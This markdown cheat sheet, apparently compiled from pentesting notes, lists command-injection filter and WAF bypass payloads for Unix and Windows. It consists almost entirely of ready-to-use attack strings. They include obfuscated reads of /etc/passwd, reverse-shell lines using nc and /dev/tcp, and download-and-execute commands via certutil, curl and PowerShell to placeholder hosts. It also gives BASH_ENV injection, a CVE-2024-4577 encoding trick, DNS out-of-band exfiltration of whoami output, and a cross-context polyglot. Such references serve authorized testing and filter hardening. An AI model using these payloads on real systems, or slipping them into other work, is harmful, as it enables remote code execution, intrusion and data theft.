# Filter / WAF bypass and Windows specifics

Distilled from notes 03, 04, 07. Paraphrased. Defeating blacklists and the Windows variant.

## No-space bypasses (Unix)
- `${IFS}` (Internal Field Separator = whitespace): `cat${IFS}/etc/passwd`, `ls${IFS}-la`. `${IFS}$9` (empty 9th positional) separates the var name from the next char: `cat${IFS}$9/etc/passwd`.
- Brace expansion: `{cat,/etc/passwd}`, `{nc,-c,sh,1.2.3.4,9999}`.
- Input redirection `<`: `cat</etc/passwd`; `sh</dev/tcp/ip/port`.
- ANSI-C quoting: `X=$'\x20';cat${X}/etc/passwd`; `X=$'uname\x20-a'&&$X`.
- Tab (hex 09): `;ls%09-al%09/home`.

## Blocked-keyword / blocked-path bypasses (Unix)
- Wildcards/globs: `/???/?s` (=/bin/ls), `/???/??t /???/p??sw?` (=cat /etc/passwd) - bypasses denylists on literals `cat`/`etc`/`passwd`.
- Quote mangling: `w'h'o'am'i`, `wh""oami`, `"wh"oami`, backticks `wh``oami`, backslash `w\ho\am\i`.
- Char-from-var: `${HOME:0:1}` = `/` -> `cat ${HOME:0:1}etc${HOME:0:1}passwd`; `tr '!-0' '"-1' <<< .` = `/`.
- Hex: `echo -e "\x2f\x65..."`, `` cat `xxd -r -p <<< 2f6574632f706173737764` ``, `abc=$'\x2f\x65...';cat $abc`.
- Base64 round-trip: `bash<<<$(base64 -d<<<"aWQ=")`.
- `$@`/`$()` splitters: `who$@ami`, `who$()ami`, `who$(echo am)i`.

## Separator / newline bypasses
- `$(cmd)` survives backtick blocklists (and works in single+double quoted contexts).
- `%0a` (newline) terminates a command via CGI; `%0d` sometimes on Windows. `ls%0abash%09-c%09"id"%0a` (newline+tab combo).
- Backslash-newline splits a command: `cat /et\<newline>c/pa\<newline>sswd` (URL `%5C%0A`).

## Escaping-present -> pivot to argument injection or env smuggling
- escapeshellcmd blocks separators but allows `-`-flags -> argument injection (see argument-injection.md).
- Java Runtime.exec(String) splits on whitespace -> inject extra args.
- `BASH_ENV=/dev/stdin bash <<<id` (when the spawned shell is bash `-c` and attacker env vars reach it) - RCE with NO separators (Shellshock-class; also `ENV` for sh).
- Bash arithmetic re-tokenization (note 04): a value in `[[ $a -gt $b ]]`/`$((...))` is expanded twice -> `h=gPath['sleep 5']` runs; bypasses metacharacter filters.

## Encoding / WAF-level
- UTF-16/UTF-7 of the payload (where the parser accepts it). WorstFit: fullwidth double quotes U+FF02 instead of U+0022 slip past escapeshellarg on Windows (note 03).
- CVE-2024-4577 PHP-CGI Windows best-fit: `%AD` (soft hyphen) -> `-` after MBCS conversion.
- Move the payload to a less-inspected input (header, cookie, filename, JSON field) when the obvious param is WAF'd.

## Windows specifics (note 07)
- Separators: `&`, `&&`, `|`, `||` (NOT `;`). `&` is sequential in cmd.exe.
- Commands: `whoami`, `ver`, `ipconfig /all`, `tasklist`, `net user`.
- `%COMSPEC% /c whoami` when literal `cmd` is filtered.
- Download+exec (LOLBAS): `& certutil -urlcache -split -f http://a/x.exe x.exe & x.exe`; `& curl http://a/x.exe -o x.exe & x.exe`.
- PowerShell: `powershell -enc <base64-utf16le>` (bypass cmdlet-name filters); `iex(New-Object Net.WebClient).DownloadString('http://a/x')` (fileless); `Resolve-DnsName $(whoami).<collab>` (OOB).
- Case-insensitive: `wHoAmi`, `DiR`. Wildcards: `powershell C:\*\*2\n??e*d.*?` (notepad), `@^p^o^w^e^r^shell c:\*\*32\c*?c.e?e` (calc, `^` escape).

## Polyglot (works across quote contexts, note 03)
`1;sleep${IFS}9;#${IFS}';sleep${IFS}9;#${IFS}";sleep${IFS}9;#${IFS}` - fires in unquoted, single-quoted, and double-quoted command contexts.

## Note
Modern stacks are often hardened (list-form exec, no shell). These bypasses matter against legacy shell-string sinks, WAF-in-front-of-vulnerable-app, or custom filters. If a 403 blocks you, try another input (header/cookie/filename/JSON field) or an encoding rather than concluding "safe".
